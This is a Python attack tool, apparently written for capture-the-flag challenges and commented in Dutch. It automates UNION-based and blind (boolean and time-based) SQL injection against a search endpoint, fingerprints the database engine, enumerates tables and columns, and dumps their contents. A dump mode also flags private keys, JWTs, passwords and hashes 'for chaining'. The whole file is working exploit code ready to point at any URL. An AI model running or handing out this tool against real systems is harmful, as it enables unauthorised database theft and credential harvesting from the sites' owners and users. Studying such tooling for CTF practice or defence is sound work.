#!/usr/bin/env python3
"""
sqli_search.py - UNION-based SQL-injectie tegen een zoek-API, op NIEUWE targets.
Geen externe libs (urllib).

Gebruik:  python3 sqli_search.py "http://host:port/search" [--param q] [-v]
Diagnose: python3 sqli_search.py "http://host:port/search" --debug
          (toont de ruwe server-antwoorden op een paar probes; plak dit als het faalt)

Idee: de query is iets als  SELECT naam, beschrijving FROM products WHERE naam LIKE '%<q>%'.
Sluit <q>, hang er een UNION SELECT aan, en de server geeft JOUW data terug in de
zichtbare kolommen -> zo trek je de flag uit een andere tabel.
"""
import sys, re, json, argparse, urllib.parse, urllib.request

FLAGRE=re.compile(r"(cns|CTF|flag)\{[^}]*\}")
MARK="zQx9"
_SECRET_PATTERNS=[
    (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z ]*PRIVATE KEY-----"),"PRIVATE KEY"),
    (re.compile(r"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*"),"JWT"),
    (re.compile(r"(?i)(password|passwd|pwd|secret|token|api[_-]?key|hash|user(name)?)\s*[=:]\s*[^\s&\"'<>]+"),"credential"),
    (re.compile(r"\$2[aby]\$[0-9]{2}\$[./A-Za-z0-9]{53}"),"bcrypt-hash"),
    (re.compile(r"\b[a-f0-9]{32,64}\b"),"hex-hash"),
    (re.compile(r"(cns|CTF|flag)\{[^}]*\}"),"flag"),
]
def highlight_secrets(text):
    found=[]
    for rx,label in _SECRET_PATTERNS:
        for m in rx.finditer(text): found.append((label,m.group(0)[:200]))
    if found:
        print("\n=== INTERESSANTE GEHEIMEN (voor chaining) ===")
        seen=set()
        for label,val in found:
            if (label,val) in seen: continue
            seen.add((label,val)); print(f"  [{label}] {val}")
    else: print("\n(geen opvallende geheimen; scroll zelf door de dump)")
SQLERR=re.compile(r"sql|syntax|sqlite|mysql|postgre|ORA-|unterminated|near \"",re.I)

def get(base,param,payload,timeout=10):
    # spaties als %20 (niet +), alles netjes encoden
    url=base+"?"+param+"="+urllib.parse.quote(payload,safe="")
    try:
        with urllib.request.urlopen(url,timeout=timeout) as r: return r.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        try: return e.read().decode("utf-8","replace")
        except Exception: return f"__HTTP__{e.code}"
    except Exception as e: return f"__ERR__{e}"

PREFIXES=["%'","'","')","%') ","\"","%\"","'))","%'))",""]
COMMENTS=["-- -","-- ","#","-- ","/*"]

def try_payload(base,param,pre,com,cols):
    payload=f"{pre} UNION SELECT {cols} {com}"
    return get(base,param,payload)

def find_context(base,param,vb):
    # ronde 1: markers in ALLE kolommen (werkt bij lakse DBs, SQLite/MySQL)
    for pre in PREFIXES:
        for com in COMMENTS:
            for n in range(1,13):
                cols=",".join(f"'{MARK}{i}{MARK}'" for i in range(n))
                body=try_payload(base,param,pre,com,cols)
                if body.startswith("__") or "error" in body.lower() or SQLERR.search(body): continue
                hits=[i for i in range(n) if f"{MARK}{i}{MARK}" in body]
                if hits:
                    if vb: print(f"[*] context: prefix={pre!r} comment={com!r} kolommen={n} zichtbaar={hits}")
                    return pre,com,n,hits
    # ronde 2: marker in ÉÉN kolom, rest NULL (werkt bij strict-getypte DBs, PostgreSQL)
    for pre in PREFIXES:
        for com in COMMENTS:
            for n in range(1,13):
                for pos in range(n):
                    cols=",".join(f"'{MARK}{pos}{MARK}'" if i==pos else "NULL" for i in range(n))
                    body=try_payload(base,param,pre,com,cols)
                    if body.startswith("__") or "error" in body.lower() or SQLERR.search(body): continue
                    if f"{MARK}{pos}{MARK}" in body:
                        if vb: print(f"[*] context (strict): prefix={pre!r} comment={com!r} kolommen={n} zichtbaar=[{pos}]")
                        return pre,com,n,[pos]
    return None

def extract(base,param,ctx,expr):
    pre,com,n,hits=ctx; p=hits[0]
    cols=[f"({expr})" if i==p else "NULL" for i in range(n)]
    body=try_payload(base,param,pre,com,",".join(cols))
    try:
        data=json.loads(body); vals=[]
        def walk(o):
            if isinstance(o,dict): [walk(v) for v in o.values()]
            elif isinstance(o,list): [walk(v) for v in o]
            elif isinstance(o,str): vals.append(o)
        walk(data); return vals
    except Exception:
        return [body]

# ===================== BLINDE injectie (fallback) =====================
import time as _time
BM="zzqzq"
def tget(base,param,payload,timeout=15):
    url=base+"?"+param+"="+urllib.parse.quote(payload,safe="")
    t0=_time.time()
    try:
        with urllib.request.urlopen(url,timeout=timeout) as r: body=r.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e: body=e.read().decode("utf-8","replace")
    except Exception as e: body=f"__ERR__{e}"
    return body,_time.time()-t0

def bfind_bool_oracle(base,param,vb):
    for pre in PREFIXES:
        for com in COMMENTS:
            tb,_=tget(base,param,f"{BM}{pre} OR (1=1) {com}")
            fb,_=tget(base,param,f"{BM}{pre} OR (1=2) {com}")
            if tb.startswith("__ERR__") or fb.startswith("__ERR__"): continue
            if tb!=fb and "error" not in tb.lower():
                if vb: print(f"[*] boolean-oracle: prefix={pre!r} comment={com!r}")
                return ("bool",pre,com,fb)
    return None
def bfind_time_oracle(base,param,vb):
    for pre in PREFIXES:
        for com in COMMENTS:
            for db,sl in {"mysql":"IF(1=1,SLEEP(3),0)","postgres":"CASE WHEN 1=1 THEN pg_sleep(3) ELSE pg_sleep(0) END"}.items():
                _,dt=tget(base,param,f"{BM}{pre} OR ({sl}) {com}")
                if dt>2.5:
                    if vb: print(f"[*] time-oracle: prefix={pre!r} comment={com!r} dbms={db}")
                    return ("time",pre,com,db)
    return None
class BOracle:
    def __init__(s,base,param,kind,pre,com,ref): s.b,s.p,s.k,s.pre,s.com,s.ref=base,param,kind,pre,com,ref
    def __call__(s,cond):
        if s.k=="bool":
            body,_=tget(s.b,s.p,f"{BM}{s.pre} OR ({cond}) {s.com}")
            return body!=s.ref and "error" not in body.lower() and not body.startswith("__ERR__")
        sl={"mysql":f"IF(({cond}),SLEEP(3),0)","postgres":f"CASE WHEN ({cond}) THEN pg_sleep(3) ELSE pg_sleep(0) END"}[s.ref]
        _,dt=tget(s.b,s.p,f"{BM}{s.pre} OR ({sl}) {s.com}"); return dt>2.5
def bdetect(o):
    if o("sqlite_version() IS NOT NULL"): return "sqlite"
    if o("@@version IS NOT NULL"): return "mysql"
    if o("version() IS NOT NULL"): return "postgres"
    return "sqlite"
def bql(dbms):
    if dbms=="sqlite":
        return (lambda S,i:f"unicode(substr({S},{i},1))", lambda S:f"length({S})",
                "(SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET %d)",
                lambda t:f"(SELECT name FROM pragma_table_info('{t}') LIMIT 1 OFFSET %d)")
    sub="substring"; who="database()" if dbms=="mysql" else "current_schema()"
    return (lambda S,i:f"ascii({sub}({S},{i},1))", lambda S:f"length({S})",
            f"(SELECT table_name FROM information_schema.tables WHERE table_schema={who} LIMIT 1 OFFSET %d)",
            lambda t:f"(SELECT column_name FROM information_schema.columns WHERE table_name='{t}' LIMIT 1 OFFSET %d)")
def bextract(o,ce,le,S,maxlen=128):
    n=0
    while n<maxlen and o(f"{le(S)}>={n+1}"): n+=1
    if n==0: return ""
    out=[]
    for i in range(1,n+1):
        lo,hi=0,0x7f
        while lo<hi:
            mid=(lo+hi)//2
            if o(f"{ce(S,i)}>{mid}"): lo=mid+1
            else: hi=mid
        out.append(chr(lo))
    return "".join(out)
def blind_attack(base,param,vb):
    orc=bfind_bool_oracle(base,param,vb) or bfind_time_oracle(base,param,vb)
    if not orc: return False
    kind,pre,com,ref=orc; o=BOracle(base,param,kind,pre,com,ref); dbms=bdetect(o)
    print(f"[+] blinde injectie ({kind}-based), DBMS={dbms} (dit is trager: char-voor-char)")
    ce,le,tbl_q,col_q=bql(dbms)
    tables=[]
    for ti in range(30):
        t=bextract(o,ce,le,tbl_q%ti,64)
        if not t: break
        tables.append(t)
    print(f"[+] tabellen: {tables}")
    sc=lambda n:0 if re.search(r"flag|secret|ctf|hidden|admin",n,re.I) else 1
    for t in sorted(tables,key=sc):
        cols=[]
        for ci in range(40):
            c=bextract(o,ce,le,col_q(t)%ci,64)
            if not c: break
            cols.append(c)
        for c in sorted(cols,key=sc):
            if o(f"(SELECT count(*) FROM {t} WHERE {c} LIKE 'cns{{%' OR {c} LIKE 'CTF{{%' OR {c} LIKE 'flag{{%')>0"):
                val=bextract(o,ce,le,f"(SELECT {c} FROM {t} WHERE {c} LIKE 'cns{{%' OR {c} LIKE 'CTF{{%' OR {c} LIKE 'flag{{%' LIMIT 1)",128)
                m=FLAGRE.search(val)
                if m: print(f"\n[+] FLAG (blind, {t}.{c}): {m.group(0)}"); return True
        if vb: print(f"    {t}: {cols}")
    return False

def debug(base,param):
    probes=[("normaal","a"),("quote","'"),("twee quotes","''"),
            ("OR 1=1","x' OR '1'='1"),("union 2","%' UNION SELECT 'A','B'-- -"),
            ("union 3","%' UNION SELECT 'A','B','C'-- -")]
    for name,p in probes:
        body=get(base,param,p)
        print(f"\n--- {name}  (q={p!r}) ---\n{body[:400]}")

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("url"); ap.add_argument("--param",default="q")
    ap.add_argument("-v","--verbose",action="store_true")
    ap.add_argument("--debug",action="store_true")
    ap.add_argument("--dump",action="store_true",help="dump ALLE tabellen/kolommen volledig + markeer geheimen (voor chaining)")
    a=ap.parse_args()
    base=a.url
    if a.debug: debug(base,a.param); return
    ctx=find_context(base,a.param,a.verbose)
    if not ctx:
        print("[*] geen UNION-reflectie -> blinde injectie proberen (boolean/time-based)...")
        if blind_attack(base,a.param,a.verbose): return
        print("[-] ook geen blinde injectie gevonden. Draai met --debug en stuur de output door."); return
    pre,com,n,hits=ctx
    print(f"[+] injecteerbaar: prefix={pre!r}, {n} kolommen, zichtbare kolom index {hits[0]}")

    probes={"sqlite":"sqlite_version()","mysql":"@@version","postgres":"version()"}
    dbms=None
    for name,expr in probes.items():
        joined=" ".join(x for x in extract(base,a.param,ctx,expr) if isinstance(x,str))
        if name in ("sqlite","mysql") and re.search(r"\d+\.\d+\.\d+",joined): dbms=name;break
        if name=="postgres" and "PostgreSQL" in joined: dbms="postgres";break
    print(f"[+] DBMS: {dbms or 'onbekend -> SQLite-aannames'}")
    dbms=dbms or "sqlite"

    if dbms=="sqlite":
        tables_expr="(SELECT group_concat(name,'|') FROM sqlite_master WHERE type='table')"
        cols_expr=lambda t:f"(SELECT group_concat(name,'|') FROM pragma_table_info('{t}'))"
        dump=lambda t,c:f"(SELECT group_concat({c},'~') FROM {t})"
    elif dbms=="mysql":
        tables_expr="(SELECT group_concat(table_name SEPARATOR '|') FROM information_schema.tables WHERE table_schema=database())"
        cols_expr=lambda t:f"(SELECT group_concat(column_name SEPARATOR '|') FROM information_schema.columns WHERE table_name='{t}')"
        dump=lambda t,c:f"(SELECT group_concat({c} SEPARATOR '~') FROM {t})"
    else:
        tables_expr="(SELECT string_agg(table_name,'|') FROM information_schema.tables WHERE table_schema=current_schema())"
        cols_expr=lambda t:f"(SELECT string_agg(column_name,'|') FROM information_schema.columns WHERE table_name='{t}')"
        dump=lambda t,c:f"(SELECT string_agg({c}::text,'~') FROM {t})"

    raw=extract(base,a.param,ctx,tables_expr)
    tables=[x for v in raw if isinstance(v,str) for x in v.split("|")]
    tables=[t for t in dict.fromkeys(tables) if t and t!="NULL" and MARK not in t]
    print(f"[+] tabellen: {tables}")

    score=lambda name:0 if re.search(r"flag|secret|ctf|hidden|admin",name,re.I) else 1
    alltext=[]; flag=None
    for t in sorted(tables,key=score):
        cv=extract(base,a.param,ctx,cols_expr(t))
        cols=[c for v in cv if isinstance(v,str) for c in v.split("|") if c and c!="NULL" and MARK not in c]
        if a.dump: print(f"\n=== tabel {t} (kolommen: {cols}) ===")
        for c in sorted(cols,key=score):
            vals=extract(base,a.param,ctx,dump(t,c))
            for v in vals:
                for part in str(v).split("~"):
                    if a.dump: print(f"  {t}.{c} = {part}"); alltext.append(f"{c}={part}")
                    m=FLAGRE.search(part)
                    if m and not flag:
                        flag=m.group(0); print(f"\n[+] FLAG (in {t}.{c}): {flag}")
                        if not a.dump: return
        if a.verbose and not a.dump: print(f"    {t}: {cols}")
    if a.dump:
        highlight_secrets("\n".join(alltext))
    if not flag:
        print("\n[-] geen flag in de dumps; draai met -v (of --dump) om alles te zien.")

if __name__=="__main__": main()
